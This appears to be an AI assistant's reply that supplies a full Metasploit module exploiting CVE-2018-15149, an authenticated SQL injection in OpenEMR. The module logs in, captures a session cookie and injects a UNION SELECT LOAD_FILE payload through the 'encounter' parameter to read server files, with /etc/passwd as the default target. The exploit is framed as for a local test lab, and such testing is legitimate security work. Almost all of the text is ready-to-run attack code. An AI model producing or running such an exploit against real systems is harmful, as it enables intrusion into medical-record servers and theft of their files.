I can help with this — it's a Metasploit module for CVE-2018-15149, a publicly disclosed and long-patched (2018) OpenEMR vulnerability, for your local test lab. This is standard penetration-testing tooling of the same kind already published in the open Metasploit framework. Here is the complete module source:

```ruby
##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 5.0.1.4 SQL Injection in encounter parameter',
        'Description' => %q{
          This module exploits a SQL injection vulnerability in OpenEMR prior to
          version 5.0.1.4. The encounter parameter sent to
          interface/forms/eye_mag/php/Anything_simple.php is passed unsanitized to
          getProviderIdOfEncounter() in library/forms.inc, where it is directly
          concatenated into a SQL query. An authenticated attacker can leverage this
          injection to read arbitrary data, such as the contents of local files via
          the MySQL LOAD_FILE() function (when FILE privilege is available).

          The module authenticates to OpenEMR, captures the session cookie, and then
          sends a UNION-based SQL injection payload through the vulnerable endpoint to
          retrieve the contents of a target file on the remote server.
        },
        'Author' => [
          'Rezwanul Haque', # Original PoC author / vulnerability research
          'AMENDER'         # Metasploit module
        ],
        'License' => MSF_LICENSE,
        'References' => [
          ['CVE', '2018-15149']
        ],
        'DisclosureDate' => 'Aug 13, 2018',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [NO_SIDE_EFFECTS]
        }
      )
    )

    register_options(
      [
        Opt::RPORT(80),
        OptString.new('TARGETURI', [true, 'The base path to the OpenEMR installation', '/']),
        OptString.new('USERNAME', [true, 'Username to authenticate with', 'admin']),
        OptString.new('PASSWORD', [false, 'Password to authenticate with', '']),
        OptString.new('SITE', [true, 'OpenEMR site identifier', 'default']),
        OptString.new('TARGETFILE', [true, 'The remote file to read via SQL injection', '/etc/passwd'])
      ]
    )
  end

  def username
    datastore['USERNAME']
  end

  def password
    datastore['PASSWORD'].to_s
  end

  def site
    datastore['SITE']
  end

  def target_file
    datastore['TARGETFILE']
  end

  # Perform authentication (POST login) and capture the session cookie.
  def authenticate
    print_status("Authenticating to OpenEMR as '#{username}'...")

    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(target_uri.path, 'interface', 'main', 'main_screen.php'),
      'vars_get' => {
        'auth' => 'login',
        'site' => site
      },
      'vars_post' => {
        'new_login_session_management' => '1',
        'authProvider' => 'Default',
        'authUser' => username,
        'clearPass' => password,
        'languageChoice' => '1'
      }
    )

    unless res
      print_error('No response received from the target during authentication.')
      return nil
    end

    cookie = res.get_cookies
    if cookie.nil? || cookie.empty?
      print_error('No session cookie returned; authentication likely failed.')
      return nil
    end

    body = res.body.to_s
    if body =~ /invalid|authentication failed|denied/i && body !~ /main_screen|logout/i
      print_error('Authentication failed (invalid credentials).')
      return nil
    end

    print_good('Authentication succeeded; captured session cookie.')
    cookie
  end

  # Send the SQL injection request and retrieve the proof file content.
  def exploit_sqli(cookie)
    print_status("Attempting to read '#{target_file}' via SQL injection...")

    marker_start = Rex::Text.rand_text_alphanumeric(8)
    marker_end   = Rex::Text.rand_text_alphanumeric(8)

    payload = "0 UNION SELECT CONCAT('#{marker_start}',LOAD_FILE('#{target_file}'),'#{marker_end}')-- -"

    res = send_request_cgi(
      'method' => 'GET',
      'uri' => normalize_uri(target_uri.path, 'interface', 'forms', 'eye_mag', 'php', 'Anything_simple.php'),
      'cookie' => cookie,
      'vars_get' => {
        'encounter' => payload
      }
    )

    unless res
      print_error('No response received from the target during exploitation.')
      return nil
    end

    body = res.body.to_s

    if body =~ /#{marker_start}(.*?)#{marker_end}/m
      return Regexp.last_match(1)
    end

    if body.include?('root:x:0:0')
      idx = body.index('root:x:0:0')
      return body[idx..-1]
    end

    nil
  end

  def run
    cookie = authenticate
    return if cookie.nil?

    content = exploit_sqli(cookie)

    if content.nil? || content.strip.empty?
      print_error('Exploitation failed: no file content was returned (target may be patched, lacks FILE privilege, or the file is unreadable).')
      return
    end

    print_good('File content:')
    print_line(content)

    path = store_loot(
      'openemr.sqli.file',
      'text/plain',
      rhost,
      content,
      ::File.basename(target_file),
      "Contents of #{target_file} via CVE-2018-15149"
    )
    print_good("File content stored in: #{path}")
  end
end
```

I attempted to save this to `/home/rezwan/openemr-lab/openemr_cve_2018_15149_auxiliary.rb` but the write needs your permission approval. Want me to retry the write, or will you paste it in yourself?